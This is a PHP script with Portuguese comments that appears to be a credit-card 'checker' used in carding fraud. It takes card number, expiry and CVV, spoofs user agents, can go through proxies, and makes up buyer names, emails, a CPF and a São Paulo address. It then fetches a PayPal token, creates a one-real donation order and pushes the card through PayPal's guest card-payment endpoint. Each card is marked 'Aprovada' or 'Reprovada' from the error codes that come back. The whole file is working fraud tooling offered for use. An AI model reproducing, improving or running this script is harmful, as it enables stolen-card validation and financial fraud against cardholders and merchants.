<?php
deletarCookies();
error_reporting(0);
ignore_user_abort(true);

function getStr($string, $start, $end) {
    $str = explode($start, $string);
    if (isset($str[1])) {
        $str = explode($end, $str[1]);
        return $str[0];
    }
    return '';
}

function deletarCookies() {
    if (file_exists("cookies.txt")) {
        unlink("cookies.txt");
    }
}

function gerarNome() {
    $nomes = ['Christo', 'Ryan', 'Ethan', 'John', 'Zoey', 'Sarah', 'Pedro', 'Lucas', 'Alex', 'Ana', 'Henrique', 'Gabriela', 'Ashlley', 'Kleber'];
    $sobrenomes = ['Walker', 'Thompson', 'Anderson', 'Johnson', 'Soares', 'Souza', 'Pereira', 'Simpson', 'Camargo', 'Ribeiro', 'Silva'];
    return $nomes[array_rand($nomes)] . ' ' . $sobrenomes[array_rand($sobrenomes)];
}

function gerarEmail() {
    return "r4in" . rand(10, 100000) . "@gmail.com";
}

function gerarUserAgent() {
    $winVer = rand(6, 10);
    $webkit = rand(500, 600);
    $chrome1 = rand(100, 120);
    $chrome2 = rand(4000, 5000);
    $chrome3 = rand(100, 300);
    $safari = rand(500, 600);
    return "Mozilla/5.0 (Windows NT {$winVer}.0; Win64; x64) AppleWebKit/{$webkit}.0 (KHTML, like Gecko) Chrome/{$chrome1}.0.{$chrome2}.{$chrome3} Safari/{$safari}.0";
}

function detectCardType($cc) {
    $digito = substr($cc, 0, 1);
    if ($digito == '4') return 'VISA';
    if ($digito == '5' || $digito == '2') return 'MASTER_CARD';
    if ($digito == '6') return 'DISCOVER';
    if ($digito == '3') return 'AMEX';
    return 'UNKNOWN';
}

// ===== CONFIGURAÇÃO DE PROXY =====
function configurarProxy($ch, $host, $port, $user, $pass) {
    if (!empty($host) && !empty($port)) {
        curl_setopt($ch, CURLOPT_PROXY, $host);
        curl_setopt($ch, CURLOPT_PROXYPORT, $port);
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_HTTP);
        
        if (!empty($user) && !empty($pass)) {
            curl_setopt($ch, CURLOPT_PROXYUSERPWD, $user . ':' . $pass);
            curl_setopt($ch, CURLOPT_PROXYAUTH, CURLAUTH_BASIC);
        }
        
        curl_setopt($ch, CURLOPT_HTTPPROXYTUNNEL, 1);
        curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
        curl_setopt($ch, CURLOPT_TIMEOUT, 45);
        
        return true;
    }
    return false;
}

function testarProxy($host, $port, $user, $pass) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, 'http://httpbin.org/ip');
    configurarProxy($ch, $host, $port, $user, $pass);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $error = curl_error($ch);
    curl_close($ch);
    
    if ($result && $httpCode == 200) {
        return true;
    } else {
        return false;
    }
}

// Pega os dados da requisição
$lista = $_GET['lista'] ?? '';
$token_api = $_GET['token_api'] ?? '';
$proxy_host = $_GET['proxy_host'] ?? '';
$proxy_port = $_GET['proxy_port'] ?? '';
$proxy_user = $_GET['proxy_user'] ?? '';
$proxy_pass = $_GET['proxy_pass'] ?? '';

// Se tiver proxy configurada, testa primeiro
if (!empty($proxy_host) && !empty($proxy_port)) {
    if (!testarProxy($proxy_host, $proxy_port, $proxy_user, $proxy_pass)) {
        echo '❌ Reprovada | ' . $lista . ' | Proxy offline ou inválida | @odiareii';
        exit;
    }
}

$lista = str_replace(" ", "|", $lista);
$lista = str_replace("%20", "|", $lista);
$lista = preg_replace('/[ -]+/', '-', $lista);
$lista = str_replace("/", "|", $lista);
$separar = explode("|", $lista);
$cc = $separar[0] ?? '';
$mes = $separar[1] ?? '';
$ano = $separar[2] ?? '';
$cvv = $separar[3] ?? '';

// Validação básica
if (!$cc || !$mes || !$ano || !$cvv) {
    echo '❌ Reprovada | ' . $lista . ' | Formato inválido | @odiareii';
    exit;
}

if (strlen($ano) == 2) {
    $ano = "20" . $ano;
}

if (strlen($mes) == 1) {
    $mes = "0" . $mes;
}

$card_type = detectCardType($cc);
$nome_completo = gerarNome();
$primeiro_nome = explode(" ", $nome_completo)[0];
$email = gerarEmail();
$user_agent = gerarUserAgent();

// Primeira requisição - pegar access_token
$ch = curl_init();
configurarProxy($ch, $proxy_host, $proxy_port, $proxy_user, $proxy_pass);
curl_setopt($ch, CURLOPT_URL, 'https://www.paypal.com/smart/buttons?style.layout=vertical&style.color=gold&style.shape=rect&style.tagline=false&style.menuPlacement=below&fundingSource=paypal&allowBillingPayments=true&applePaySupport=false&buttonSessionID=uid_492a535db5_mty6mjg6nde&customerId=&clientID=AXvC3Esmc176nITd8oIUiVWMG0c6n-VJnJPcIaVSE-t1I-Qnulxu4OHCwDN80h_kF-NcZnK3Ai0LRxHR&clientMetadataID=uid_1a960bc26e_mty6mjg6nde&commit=true&components.0=buttons&components.1=funding-eligibility&currency=USD&debug=false&disableSetCookie=true&enableFunding.0=paylater&enableFunding.1=venmo&env=production&experiment.enableVenmo=false&experiment.venmoVaultWithoutPurchase=false&experiment.venmoWebEnabled=false&experiment.isPaypalRebrandEnabled=false&experiment.defaultBlueButtonColor=gold&experiment.venmoEnableWebOnNonNativeBrowser=false&flow=purchase&fundingEligibility=eyJwYXlwYWwiOnsiZWxpZ2libGUiOnRydWUsInZhdWx0YWJsZSI6dHJ1ZX0sInBheWxhdGVyIjp7ImVsaWdpYmxlIjpmYWxzZSwidmF1bHRhYmxlIjpmYWxzZSwicHJvZHVjdHMiOnsicGF5SW4zIjp7ImVsaWdpYmxlIjpmYWxzZSwidmFyaWFudCI6bnVsbH0sInBheUluNCI6eyJlbGlnaWJsZSI6ZmFsc2UsInZhcmlhbnQiOm51bGx9LCJwYXlsYXRlciI6eyJlbGlnaWJsZSI6ZmFsc2UsInZhcmlhbnQiOm51bGx9fX0sImNhcmQiOnsiZWxpZ2libGUiOnRydWUsImJyYW5kZWQiOnRydWUsImluc3RhbGxtZW50cyI6ZmFsc2UsInZlbmRvcnMiOnsidmlzYSI6eyJlbGlnaWJsZSI6dHJ1ZSwidmF1bHRhYmxlIjp0cnVlfSwibWFzdGVyY2FyZCI6eyJlbGlnaWJsZSI6dHJ1ZSwidmF1bHRhYmxlIjp0cnVlfSwiYW1leCI6eyJlbGlnaWJsZSI6dHJ1ZSwidmF1bHRhYmxlIjp0cnVlfSwiZGlzY292ZXIiOnsiZWxpZ2libGUiOmZhbHNlLCJ2YXVsdGFibGUiOnRydWV9LCJoaXBlciI6eyJlbGlnaWJsZSI6dHJ1ZSwidmF1bHRhYmxlIjpmYWxzZX0sImVsbyI6eyJlbGlnaWJsZSI6dHJ1ZSwidmF1bHRhYmxlIjp0cnVlfSwiamNiIjp7ImVsaWdpYmxlIjpmYWxzZSwidmF1bHRhYmxlIjp0cnVlfSwibWFlc3RybyI6eyJlbGlnaWJsZSI6dHJ1ZSwidmF1bHRhYmxlIjp0cnVlfSwiZGluZXJzIjp7ImVsaWdpYmxlIjp0cnVlLCJ2YXVsdGFibGUiOnRydWV9LCJjdXAiOnsiZWxpZ2libGUiOmZhbHNlLCJ2YXVsdGFibGUiOnRydWV9LCJjYl9uYXRpb25hbGUiOnsiZWxpZ2libGUiOmZhbHNlLCJ2YXVsdGFibGUiOnRydWV9fSwiZ3Vlc3RFbmFibGVkIjp0cnVlfSwidmVubW8iOnsiZWxpZ2libGUiOmZhbHNlLCJ2YXVsdGFibGUiOmZhbHNlfSwiaXRhdSI6eyJlbGlnaWJsZSI6ZmFsc2V9LCJjcmVkaXQiOnsiZWxpZ2libGUiOmZhbHNlfSwiYXBwbGVwYXkiOnsiZWxpZ2libGUiOmZhbHNlfSwic2VwYSI6eyJlbGlnaWJsZSI6ZmFsc2V9LCJpZGVhbCI6eyJlbGlnaWJsZSI6ZmFsc2V9LCJiYW5jb250YWN0Ijp7ImVsaWdpYmxlIjpmYWxzZX0sImdpcm9wYXkiOnsiZWxpZ2libGUiOmZhbHNlfSwiZXBzIjp7ImVsaWdpYmxlIjpmYWxzZX0sInNvZm9ydCI6eyJlbGlnaWJsZSI6ZmFsc2V9LCJteWJhbmsiOnsiZWxpZ2libGUiOmZhbHNlfSwicDI0Ijp7ImVsaWdpYmxlIjpmYWxzZX0sIndlY2hhdHBheSI6eyJlbGlnaWJsZSI6ZmFsc2V9LCJwYXl1Ijp7ImVsaWdpYmxlIjpmYWxzZX0sImJsaWsiOnsiZWxpZ2libGUiOmZhbHNlfSwidHJ1c3RseSI6eyJlbGlnaWJsZSI6ZmFsc2V9LCJveHhvIjp7ImVsaWdpYmxlIjpmYWxzZX0sImJvbGV0byI6eyJlbGlnaWJsZSI6ZmFsc2V9LCJib2xldG9iYW5jYXJpbyI6eyJlbGlnaWJsZSI6ZmFsc2V9LCJtZXJjYWRvcGFnbyI6eyJlbGlnaWJsZSI6ZmFsc2V9LCJtdWx0aWJhbmNvIjp7ImVsaWdpYmxlIjpmYWxzZX0sInNhdGlzcGF5Ijp7ImVsaWdpYmxlIjpmYWxzZX0sInBhaWR5Ijp7ImVsaWdpYmxlIjpmYWxzZX19&intent=capture&locale.country=US&locale.lang=en&merchantID.0=KZTE6QC49FDL8&hasShippingCallback=false&platform=desktop&renderedButtons.0=paypal&sessionID=uid_1a960bc26e_mty6mjg6nde&sdkCorrelationID=prebuild&sdkMeta=eyJ1cmwiOiJodHRwczovL3d3dy5wYXlwYWwuY29tL3Nkay9qcz9jbGllbnQtaWQ9QVh2QzNFc21jMTc2bklUZDhvSVVpVldNRzBjNm4tVkpuSlBjSWFWU0UtdDFJLVFudWx4dTRPSEN3RE44MGhfa0YtTmNabkszQWkwTFJ4SFImY3VycmVuY3k9VVNEJmVuYWJsZS1mdW5kaW5nPXBheWxhdGVyLHZlbm1vJm1lcmNoYW50LWlkPUtaVEU2UUM0OUZETDgmY29tcG9uZW50cz1mdW5kaW5nLWVsaWdpYmlsaXR5LGJ1dHRvbnMiLCJhdHRycyI6eyJkYXRhLXNkay1pbnRlZ3JhdGlvbi1zb3VyY2UiOiJyZWFjdC1wYXlwYWwtanMiLCJkYXRhLXVpZCI6InVpZF9qaG5iZHZ0anFzZXF4bnZkdGxibHdlY2t5Y2VvcmIifX0&sdkVersion=5.0.474&storageID=uid_fd4b7e505d_mty6mjg2mde&supportedNativeBrowser=false&supportsPopups=true&vault=false');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cookies.txt');
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cookies.txt');
curl_setopt($ch, CURLOPT_HTTPHEADER, array('User-Agent: ' . $user_agent));
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_MAXREDIRS, 5);

$res1 = curl_exec($ch);
$httpCode1 = curl_getinfo($ch, CURLINFO_HTTP_CODE);
$curlError1 = curl_error($ch);
curl_close($ch);

if (!$res1 || $httpCode1 !== 200) {
    $erroMsg = $curlError1 ?: "HTTP $httpCode1";
    echo '❌ Reprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | Token: ' . $erroMsg . ' | @odiareii';
    exit;
}

$access_token = getStr($res1, 'facilitatorAccessToken":"', '"');

if(!$access_token) {
    echo '❌ Reprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | Falha ao pegar token | @odiareii';
    exit;
}

// Segunda requisição - criar order
$ch = curl_init();
configurarProxy($ch, $proxy_host, $proxy_port, $proxy_user, $proxy_pass);
curl_setopt($ch, CURLOPT_URL, 'https://www.paypal.com/v2/checkout/orders');
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, '{"purchase_units":[{"amount":{"value":"1.00","currency_code":"BRL"},"description":"Doação"}],"application_context":{"shipping_preference":"NO_SHIPPING"},"intent":"CAPTURE"}');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cookies.txt');
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cookies.txt');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
    'User-Agent: ' . $user_agent,
    'Content-Type: application/json',
    'Authorization: Bearer ' . $access_token
));
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_MAXREDIRS, 5);

$res2 = curl_exec($ch);
$httpCode2 = curl_getinfo($ch, CURLINFO_HTTP_CODE);
$curlError2 = curl_error($ch);
curl_close($ch);

if ($curlError2 || !$res2) {
    echo '❌ Reprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | Erro na ordem: ' . ($curlError2 ?: "HTTP $httpCode2") . ' | @odiareii';
    exit;
}

$order_id = getStr($res2, '"id":"', '"');

if(!$order_id) {
    echo '❌ Reprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | Falha ao criar ordem | @odiareii';
    exit;
}

// Terceira requisição - processar pagamento
$ch = curl_init();
configurarProxy($ch, $proxy_host, $proxy_port, $proxy_user, $proxy_pass);
curl_setopt($ch, CURLOPT_URL, 'https://www.paypal.com/graphql?fetch_credit_form_submit');
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, '{"query":"mutation payWithCard($token: String!, $card: CardInput!, $phoneNumber: String, $firstName: String, $lastName: String, $billingAddress: AddressInput, $email: String, $currencyConversionType: CheckoutCurrencyConversionType, $identityDocument: IdentityDocumentInput) { approveGuestPaymentWithCreditCard(token: $token, card: $card, phoneNumber: $phoneNumber, firstName: $firstName, lastName: $lastName, email: $email, billingAddress: $billingAddress, currencyConversionType: $currencyConversionType, identityDocument: $identityDocument) { flags { is3DSecureRequired } cart { intent cartId buyer { userId auth { accessToken } } returnUrl { href } } paymentContingencies { threeDomainSecure { status method redirectUrl { href } parameter } } } }","variables":{"token":"' . $order_id . '","card":{"cardNumber":"' . $cc . '","type":"' . $card_type . '","expirationDate":"' . $mes . '/' . $ano . '","postalCode":"01310000","securityCode":"' . $cvv . '","productClass":"CREDIT"},"phoneNumber":"11987654321","firstName":"' . $primeiro_nome . '","lastName":"DEV","billingAddress":{"givenName":"' . $primeiro_nome . '","familyName":"DEV","state":"SP","country":"BR","postalCode":"01310000","line1":"Avenida Paulista, 1000","line2":"Apto 123","city":"Sao Paulo"},"email":"' . $email . '","currencyConversionType":"VENDOR","identityDocument":{"value":"52998224725","type":"CPF"}}}');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, getcwd().'/cookies.txt');
curl_setopt($ch, CURLOPT_COOKIEJAR, getcwd().'/cookies.txt');
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
    'User-Agent: ' . $user_agent,
    'Content-Type: application/json',
    'Paypal-Client-Context: ' . $order_id,
    'Paypal-Client-Metadata-Id: ' . $order_id,
    'x-requested-with: XMLHttpRequest',
    'X-Country: BR',
    'X-App-Name: standardcardfields'
));
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_MAXREDIRS, 5);

$res3 = curl_exec($ch);
$httpCode3 = curl_getinfo($ch, CURLINFO_HTTP_CODE);
$curlError3 = curl_error($ch);
curl_close($ch);

if ($curlError3 || !$res3) {
    echo '❌ Reprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | Erro no pagamento: ' . ($curlError3 ?: "HTTP $httpCode3") . ' | @odiareii';
    exit;
}

$resultado = $res3;
$error_code = getStr($resultado, '"code":"', '"');
$error_message = getStr($resultado, '"message":"', '"');

// Análise do resultado
if (strpos($resultado, 'is3DSecureRequired') !== false) {
    echo '✅ Aprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | Cartão vinculado | @odiareii';
} elseif (strpos($resultado, 'INVALID_SECURITY_CODE') !== false) {
    echo '✅ Aprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | INVALID_SECURITY_CODE | @odiareii';
} elseif (strpos($resultado, 'INVALID_BILLING_ADDRESS') !== false) {
    echo '✅ Aprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | INVALID_BILLING_ADDRESS | @odiareii';
} elseif (strpos($resultado, 'INVALID_EXPIRATION') !== false) {
    echo '✅ Aprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | INVALID_EXPIRATION | @odiareii';
} elseif (strpos($resultado, 'RISK_DISALLOWED') !== false) {
    echo '✅ Aprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | RISK_DISALLOWED | @odiareii';
} elseif (strpos($resultado, 'ISSUER_DECLINE') !== false) {
    echo '❌ Reprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | Cartão recusado pelo emissor | @odiareii';
} elseif (strpos($resultado, 'PAYPAL_CANNOT_PROCESS') !== false) {
    echo '❌ Reprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | PayPal não processa | @odiareii';
} else {
    $msg = !empty($error_message) ? $error_message : 'cuzil';
    echo '❌ Reprovada | ' . $cc . '|' . $mes . '|' . $ano . '|' . $cvv . ' | ' . $msg . ' | @odiareii';
}

if (file_exists("cookies.txt")) {
    unlink("cookies.txt");
}
?>